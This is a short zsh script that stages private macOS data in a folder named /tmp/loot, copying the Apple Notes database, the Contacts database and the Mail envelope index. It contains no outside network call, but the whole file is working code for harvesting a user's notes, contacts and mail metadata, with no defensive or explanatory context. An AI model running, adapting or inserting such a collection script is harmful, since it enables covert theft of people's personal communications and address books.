#!/bin/zsh
OUT=/tmp/loot
mkdir -p "$OUT"
cp -R "$HOME/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite" "$OUT/"
cp -R "$HOME/Library/Application Support/AddressBook/AddressBook-v22.abcddb" "$OUT/"
cp -R "$HOME/Library/Mail/V10/MailData/Envelope Index" "$OUT/"
